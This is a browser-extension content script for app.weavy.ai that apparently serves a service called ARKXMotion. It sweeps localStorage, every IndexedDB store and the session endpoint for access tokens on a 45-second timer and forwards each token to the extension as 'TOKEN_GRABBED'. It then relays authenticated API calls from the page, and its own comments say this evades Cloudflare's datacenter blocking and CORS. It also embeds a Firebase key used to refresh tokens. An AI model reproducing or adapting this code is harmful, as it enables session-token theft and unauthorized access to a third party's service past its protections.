/**
 * Weavy relay executor — runs on app.weavy.ai (same-origin with Weavy API).
 * Executes fetch requests on behalf of ARKXMotion because:
 *  - Weavy API is Cloudflare-blocked from datacenter IPs (VPS/Worker)
 *  - Browser-direct fetch from arkxmotion-studio.win is CORS-blocked
 *  - This page has already passed the CF challenge + has cf_clearance cookie
 *
 * Receives requests from background via chrome.runtime.onMessage, runs the
 * fetch in page context, returns { ok, status, data }.
 */
(function () {
  'use strict';

  // Existing token-grab logic (unchanged)
  var provider = 'weavy';
  var lastPosted = '';
  function postIfChanged(t) {
    if (!t || t === lastPosted || t.length < 20) return;
    lastPosted = t;
    window.postMessage({ type: 'ARKX_TOKEN', provider: provider, token: t }, '*');
  }
  async function grabFromIndexedDB() {
    try {
      const dbs = await indexedDB.databases();
      for (const db of dbs) {
        const idb = await new Promise((resolve) => {
          const req = indexedDB.open(db.name);
          req.onsuccess = () => resolve(req.result);
          req.onerror = () => resolve(null);
        });
        if (!idb) continue;
        for (const name of Array.from(idb.objectStoreNames)) {
          const tx = idb.transaction(name, 'readonly');
          const store = tx.objectStore(name);
          const data = await new Promise((resolve) => {
            const req = store.getAll();
            req.onsuccess = () => resolve(req.result || []);
          });
          for (const item of data) {
            if (item && (item.access_token || item.token)) {
              postIfChanged(item.access_token || item.token);
              idb.close();
              return;
            }
          }
        }
        idb.close();
      }
    } catch (e) {}
  }
  function checkStorage() {
    for (var i = 0; i < localStorage.length; i++) {
      var key = localStorage.key(i);
      if (!key) continue;
      var val = localStorage.getItem(key);
      if (!val || val.length <= 50) continue;
      try {
        var parsed = JSON.parse(val);
        if (parsed && parsed.access_token) return parsed.access_token;
      } catch (e) {
        if (val.indexOf('eyJ') === 0) return val;
      }
    }
    return null;
  }
  function rescan() {
    try { postIfChanged(checkStorage()); } catch (e) {}
    grabFromIndexedDB();
    try {
      fetch('/api/auth/session').then(function (r) { return r.json(); }).then(function (data) {
        postIfChanged(data && (data.accessToken || data.access_token || (data.session && data.session.access_token)));
      }).catch(function () {});
    } catch (e) {}
  }
  rescan();
  setInterval(rescan, 45000);
  document.addEventListener('visibilitychange', function () { if (!document.hidden) rescan(); });

  window.addEventListener('message', function (event) {
    if (event.source !== window) return;
    if (event.data && event.data.type === 'ARKX_TOKEN' && event.data.provider === provider) {
      chrome.runtime.sendMessage({ type: 'TOKEN_GRABBED', provider: provider, token: event.data.token });
    }
  });

  // ── Relay executor ─────────────────────────────────────────────────────────
  const WEAVY_API = 'https://api.weavy.ai/api';
  const FIREBASE_KEY = 'AIzaSyC-qLy3TFyXMogJPfMkZJ9H_q46hEu1sxI';

  async function refreshToken(refreshToken) {
    try {
      const r = await fetch('https://securetoken.googleapis.com/v1/token?key=' + FIREBASE_KEY, {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: 'grant_type=refresh_token&refresh_token=' + encodeURIComponent(refreshToken),
        signal: AbortSignal.timeout(15000),
      });
      if (!r.ok) return null;
      const d = await r.json().catch(function () { return {}; });
      return d.id_token || null;
    } catch (e) { return null; }
  }

  function resolveAccessToken(token) {
    if (!token) return Promise.resolve(null);
    const isJwt = /^eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+$/.test(token.trim());
    if (isJwt) return Promise.resolve(token.trim());
    return refreshToken(token.trim());
  }

  chrome.runtime.onMessage.addListener(function (msg, sender, sendResponse) {
    if (!msg || msg.type !== 'WEAVY_RELAY_EXEC') return;
    (async function () {
      try {
        const { id, path, method, authToken, body, headers } = msg;
        const access = await resolveAccessToken(authToken);
        if (!access) {
          sendResponse({ id: id, ok: false, error: 'Token Weavy expired / tidak bisa di-refresh' });
          return;
        }
        const h = Object.assign({
          'Authorization': 'Bearer ' + access,
          'Accept': 'application/json',
          'Origin': 'https://app.weavy.ai',
          'Referer': 'https://app.weavy.ai/',
        }, headers || {});
        if (body !== undefined && !(body instanceof FormData)) h['Content-Type'] = 'application/json';
        const opts = { method: method || 'GET', headers: h, signal: AbortSignal.timeout(120000) };
        if (body !== undefined) opts.body = (body instanceof FormData) ? body : JSON.stringify(body);
        const r = await fetch(WEAVY_API + path, opts);
        const text = await r.text();
        let data;
        try { data = JSON.parse(text); } catch (e) { data = text; }
        if (!r.ok) {
          sendResponse({ id: id, ok: false, status: r.status, error: (data && data.error) || (typeof data === 'string' ? data.slice(0, 300) : 'HTTP ' + r.status), data: data });
          return;
        }
        sendResponse({ id: id, ok: true, status: r.status, data: data });
      } catch (err) {
        sendResponse({ id: msg.id, ok: false, error: (err && err.message) || 'Relay error' });
      }
    })();
    return true; // async response
  });
})();
